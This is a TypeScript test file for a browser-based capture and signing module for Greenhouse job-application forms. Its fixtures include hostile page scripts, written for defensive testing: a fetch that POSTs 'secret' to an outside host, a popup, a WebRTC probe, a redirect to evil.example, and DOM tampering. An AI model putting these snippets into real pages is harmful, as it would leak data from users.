import { generateKeyPairSync, sign } from "node:crypto";
import { createSocket } from "node:dgram";
import { mkdtemp, readdir, realpath, rm, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { BrowserContext, Route } from "playwright";
import { describe, expect, it } from "vitest";
import { captureTrustedGreenhouseOwner, type OwnerFetchedResponse }
  from "../src/browser/trusted-greenhouse-owner-capture.js";
import { canonicalProviderCapture, verifySignedProviderCapture }
  from "../src/cloud/provider-material-attestation.js";
import { officialJobKey } from "../src/cloud/durable-journal.js";

const candidateId = "00000000-0000-4000-8000-000000000001";
const runId = "00000000-0000-4000-8000-000000000002";
const leadId = "00000000-0000-4000-8000-000000000003";
const leaseToken = "00000000-0000-4000-8000-000000000004";
const profileArtifactId = "00000000-0000-4000-8000-000000000005";
const receiptArtifactId = "00000000-0000-4000-8000-000000000006";
const postingUrl = "https://job-boards.greenhouse.io/acme/jobs/12345";
const embedUrl = "https://job-boards.greenhouse.io/embed/job_app?for=acme&token=12345";
const postUrl = "https://job-boards.greenhouse.io/acme/jobs/12345/apply";
const run = { candidateId, runId, leadId, leaseToken, profileArtifactId,
  receiptArtifactId, subjectId: "job-seeker-1", consentVersion: 1, postUrl,
  job: { provider: "greenhouse" as const, employerId: "acme", requisitionId: "12345" } };
const { privateKey, publicKey } = generateKeyPairSync("ed25519");
const privatePem = privateKey.export({ type: "pkcs8", format: "pem" }).toString();
const publicPem = publicKey.export({ type: "spki", format: "pem" }).toString();
const owner = { run, postingUrl, attestedBy: "owner-1", ownerPrivateKeyPem: privatePem,
  pdfFilename: "resume.pdf", nowEpoch: 1_800_000_000 };
const privateRead = { config: {
  privateBaseUrl: "https://abcdefghij-vpce-a1b2c3.execute-api.us-east-1.amazonaws.com/staging",
  region: "us-east-1", endpointId: "vpce-a1b2c3",
}, scope: { candidateId, runId, leaseToken } };
const form = (extra = "") => `<!doctype html><html><body>
  <form method="post" action="${postUrl}">
    <input type="hidden" name="authenticity_token" value="owner-secret">
    <label for="first_name">First name</label>
    <input id="first_name" name="first_name" value="Private Applicant" required>
    <label for="resume">Resume</label>
    <input type="file" id="resume" name="resume" accept="application/pdf" required>
    ${extra}<button type="submit">Apply</button>
  </form></body></html>`;

async function fixture(html = form(), outer = `<iframe src="${embedUrl}"></iframe>`) {
  const createdRoot = await mkdtemp(join(tmpdir(), "greenhouse-owner-test-"));
  const privateRoot = await realpath(createdRoot);
  const fetchRequest = async (route: Route): Promise<OwnerFetchedResponse> => {
    const request = route.request();
    return { status: 200, url: request.url(), headers: { "content-type": "text/html" },
      body: Buffer.from(request.url() === postingUrl ? outer : html) };
  };
  return { privateRoot, fetchRequest, close: () => rm(createdRoot,
    { recursive: true, force: true }) };
}

it("requires a matching private-read run binding before launching Chromium", async () => {
  await expect(captureTrustedGreenhouseOwner({ ...owner, privateRoot: "/tmp" }))
    .rejects.toThrow("Private Greenhouse owner read binding is unavailable");
  await expect(captureTrustedGreenhouseOwner({ ...owner, privateRoot: "/tmp",
    privateRead: { ...privateRead, scope: { ...privateRead.scope,
      runId: "00000000-0000-4000-8000-000000000099" } } }))
    .rejects.toThrow("Private Greenhouse owner read binding is unavailable");
});

describe.runIf(process.env.OPENAPPLY_BROWSER_E2E === "1")(
  "private Greenhouse owner capture", () => {
    it("captures and signs via a per-payload callback without a task private key", async () => {
      const f = await fixture();
      const signedPayloads: string[] = [];
      try {
        const { ownerPrivateKeyPem: _unused, ...withoutKey } = owner;
        const signed = await captureTrustedGreenhouseOwner({
          ...withoutKey,
          signCapture: async payload => {
            signedPayloads.push(payload.runId);
            return sign(null, canonicalProviderCapture(payload), privateKey).toString("base64");
          },
          privateRoot: f.privateRoot, testOnly: { fetchRequest: f.fetchRequest },
        });
        expect(signedPayloads).toEqual([runId]);
        expect(verifySignedProviderCapture(signed, new Map([["owner-1", publicPem]])))
          .toEqual(signed);
      } finally { await f.close(); }
    }, 30_000);

    it("renders posting and exact embed through two signed private reads", async () => {
      const f = await fixture();
      const requested: string[] = [];
      const fetcher = async (target: URL, init: RequestInit) => {
        requested.push(target.href);
        expect(init.method).toBe("GET");
        expect((init.headers as Record<string, string>).cookie).toBeUndefined();
        const resource = target.searchParams.get("resource");
        const bytes = resource === "embed" ? form() : `<iframe src="${embedUrl}"></iframe>`;
        const response = new Response(bytes, { status: 200,
          headers: { "content-type": "text/html; charset=utf-8" } });
        Object.defineProperty(response, "url", { value: target.href });
        return response;
      };
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, privateRead,
          testOnly: { privateReadPorts: { credentials: async () => ({
            accessKeyId: "AKIDEXAMPLE", secretAccessKey: "fixture", sessionToken: "fixture",
          }), fetcher: fetcher as typeof fetch } } });
        expect(signed.payload.jobKey).toBe(officialJobKey(run.job));
        expect(signed.payload.snapshot).toMatchObject({ embedUrl, postUrl });
        expect(signed.payload.hiddenValues).toEqual([
          { name: "authenticity_token", value: "owner-secret" }]);
        expect(requested).toHaveLength(2);
        expect(requested.some(url => new URL(url).searchParams.get("resource") === "embed"))
          .toBe(true);
        expect(await readdir(f.privateRoot)).toEqual([]);
      } finally { await f.close(); }
    }, 30_000);

    it("rejects a private embed redirect before the form can be captured", async () => {
      const f = await fixture();
      const fetcher = async (target: URL) => {
        const embed = target.searchParams.get("resource") === "embed";
        const response = new Response(embed ? "" : `<iframe src="${embedUrl}"></iframe>`, {
          status: embed ? 302 : 200,
          headers: { "content-type": "text/html", ...(embed ? { location: "https://evil.example" } : {}) },
        });
        Object.defineProperty(response, "url", { value: target.href });
        return response;
      };
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, privateRead,
          testOnly: { privateReadPorts: { credentials: async () => ({
            accessKeyId: "AKIDEXAMPLE", secretAccessKey: "fixture", sessionToken: "fixture",
          }), fetcher: fetcher as typeof fetch } } })).rejects.toThrow();
        expect(await readdir(f.privateRoot)).toEqual([]);
      } finally { await f.close(); }
    }, 30_000);

    it("rejects an extra asset request and ignores inert page scripts", async () => {
      const asset = await fixture(form(), `<img src="https://other.example/pixel">
        <iframe src="${embedUrl}"></iframe>`);
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: asset.privateRoot, testOnly: { fetchRequest: asset.fetchRequest } }))
          .rejects.toThrow("unapproved network access");
      } finally { await asset.close(); }
      const duplicate = await fixture(form(), `<script>
        fetch("${postingUrl}");
      </script><iframe src="${embedUrl}"></iframe>`);
      try {
        let reads = 0;
        await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: duplicate.privateRoot, testOnly: { fetchRequest: async route => {
            reads++;
            return duplicate.fetchRequest(route);
          } } });
        expect(reads).toBe(2);
      } finally { await duplicate.close(); }
      const changing = await fixture(`${form()}<script>
        const original = Document.prototype.querySelectorAll;
        let formReads = 0;
        Document.prototype.querySelectorAll = function(selector) {
          if (selector === "form" && ++formReads === 3) {
            document.querySelector("label[for=first_name]").textContent = "Changed name";
          }
          return original.call(this, selector);
        };
      </script>`);
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: changing.privateRoot, testOnly: { fetchRequest: changing.fetchRequest } });
        expect(signed.payload.snapshot).toMatchObject({ questions: expect.arrayContaining([
          expect.objectContaining({ label: "First name" }),
        ]) });
      } finally { await changing.close(); }
    }, 30_000);

    it("signs only the exact hidden token and form snapshot, then erases its profile", async () => {
      const f = await fixture();
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, testOnly: { fetchRequest: f.fetchRequest } });
        expect(verifySignedProviderCapture(signed, new Map([["owner-1", publicPem]])))
          .toEqual(signed);
        expect(signed.payload.hiddenValues).toEqual([
          { name: "authenticity_token", value: "owner-secret" }]);
        expect(signed.payload.files).toEqual([
          { name: "resume", filename: "resume.pdf", contentType: "application/pdf" }]);
        expect(JSON.stringify(signed)).not.toContain("Private Applicant");
        expect(signed.payload.snapshot).toMatchObject({ postUrl, embedUrl });
        expect(await readdir(f.privateRoot)).toEqual([]);
      } finally { await f.close(); }
    }, 30_000);

    it("keeps the original run binding when the caller mutates its run during navigation", async () => {
      const f = await fixture();
      const mutableRun = { ...run, job: { ...run.job } };
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          run: mutableRun, privateRoot: f.privateRoot,
          testOnly: { fetchRequest: f.fetchRequest, beforeNavigate: async () => {
            mutableRun.job.requisitionId = "99999";
            mutableRun.leaseToken = "00000000-0000-4000-8000-000000000099";
          } } });
        expect(signed.payload.leaseToken).toBe(leaseToken);
        expect(signed.payload.jobKey).toBe(officialJobKey(run.job));
        expect(verifySignedProviderCapture(signed, new Map([["owner-1", publicPem]])))
          .toEqual(signed);
      } finally { await f.close(); }
    }, 30_000);

    it("keeps the checked fixture callbacks when the caller mutates them before navigation", async () => {
      const f = await fixture();
      let substitutedCalls = 0;
      const testOnly = { fetchRequest: f.fetchRequest,
        beforeNavigate: async () => {
          testOnly.fetchRequest = async route => {
            substitutedCalls++;
            return { status: 302, url: route.request().url(), headers: {}, body: Buffer.alloc(0) };
          };
        } };
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, testOnly });
        expect(signed.payload.hiddenValues).toEqual([
          { name: "authenticity_token", value: "owner-secret" }]);
        expect(substitutedCalls).toBe(0);
      } finally { await f.close(); }
    }, 30_000);

    it("rejects a symlinked private root before creating a browser profile", async () => {
      const f = await fixture();
      const alias = `${f.privateRoot}-alias`;
      try {
        await symlink(f.privateRoot, alias);
        await expect(captureTrustedGreenhouseOwner({ ...owner, privateRoot: alias,
          testOnly: { fetchRequest: f.fetchRequest } }))
          .rejects.toThrow("Private owner root is unsafe");
        expect(await readdir(f.privateRoot)).toEqual([]);
      } finally { await rm(alias, { force: true }); await f.close(); }
    }, 30_000);

    it("rejects changed posting, duplicate hidden name, and script-bearing form", async () => {
      const changed = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: changed.privateRoot, postingUrl: postingUrl.replace("12345", "99999"),
          testOnly: { fetchRequest: changed.fetchRequest } }))
          .rejects.toThrow("posting is unavailable");
      } finally { await changed.close(); }
      const duplicate = await fixture(form('<input type="hidden" name="authenticity_token" value="second">'));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: duplicate.privateRoot, testOnly: { fetchRequest: duplicate.fetchRequest } }))
          .rejects.toThrow();
      } finally { await duplicate.close(); }
      const script = await fixture(form('<script>window.bad = true</script>'));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: script.privateRoot, testOnly: { fetchRequest: script.fetchRequest } }))
          .rejects.toThrow("Executable markup");
      } finally { await script.close(); }
    }, 30_000);

    it("rejects session cookies, browser storage, and a second frame", async () => {
      const cookie = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: cookie.privateRoot, testOnly: { fetchRequest: cookie.fetchRequest,
            beforeNavigate: async (context: BrowserContext) => {
              await context.addCookies([{ name: "session", value: "secret", url: postingUrl }]);
            } } })).rejects.toThrow("Fresh private");
      } finally { await cookie.close(); }
      const storage = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: storage.privateRoot, testOnly: { fetchRequest: storage.fetchRequest,
            beforeNavigate: async (context: BrowserContext) => {
              await context.addInitScript(() => localStorage.setItem("session", "unexpected"));
            } } })).rejects.toThrow("Session-bearing");
      } finally { await storage.close(); }
      const second = await fixture(form(), `<iframe src="${embedUrl}"></iframe><iframe src="${embedUrl}"></iframe>`);
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: second.privateRoot, testOnly: { fetchRequest: second.fetchRequest } }))
          .rejects.toThrow("embed is unavailable");
      } finally { await second.close(); }
    }, 30_000);

    it("rejects unsafe hidden values and missing PDF binding", async () => {
      const unsafe = await fixture(form().replace("owner-secret", "&lt;script&gt;"));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: unsafe.privateRoot, testOnly: { fetchRequest: unsafe.fetchRequest } }))
          .rejects.toThrow("unsafe");
      } finally { await unsafe.close(); }
      const missingPdf = await fixture();
      try {
        const { pdfFilename: _unused, ...withoutPdf } = owner;
        await expect(captureTrustedGreenhouseOwner({ ...withoutPdf,
          privateRoot: missingPdf.privateRoot,
          testOnly: { fetchRequest: missingPdf.fetchRequest } }))
          .rejects.toThrow("filename is unavailable");
      } finally { await missingPdf.close(); }
    }, 30_000);

    it("does not execute employer fetch, popup, or WebRTC UDP scripts", async () => {
      const udp = createSocket("udp4");
      await new Promise<void>(resolve => udp.bind(0, "127.0.0.1", resolve));
      const port = (udp.address() as { port: number }).port;
      let packets = 0;
      udp.on("message", () => { packets++; });
      const blocked: string[] = [];
      const html = `<script>
        fetch("https://other.example/collect", { method: "POST", body: "secret" });
        window.open("https://other.example/popup", "_blank");
        const pc = new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});
        pc.createDataChannel('probe');
        pc.createOffer().then(offer => pc.setLocalDescription(offer));
      </script><iframe src="${embedUrl}"></iframe>`;
      const f = await fixture(form(), html);
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, testOnly: { fetchRequest: f.fetchRequest,
            onBlockedRequest: url => blocked.push(url) } });
        expect(signed.payload.snapshot).toMatchObject({ embedUrl });
        await new Promise(resolve => setTimeout(resolve, 500));
        expect(blocked).toEqual([]);
        expect(packets).toBe(0);
      } finally { udp.close(); await f.close(); }
    }, 30_000);

    it("rejects a posting redirect before the browser follows it", async () => {
      const f = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner,
          privateRoot: f.privateRoot, testOnly: { fetchRequest: async route =>
            ({ status: 302, url: route.request().url(),
              headers: { "content-type": "text/html", location: "https://other.example" },
              body: Buffer.alloc(0) }) } })).rejects.toThrow();
        expect(await readdir(f.privateRoot)).toEqual([]);
      } finally { await f.close(); }
    }, 30_000);
  });
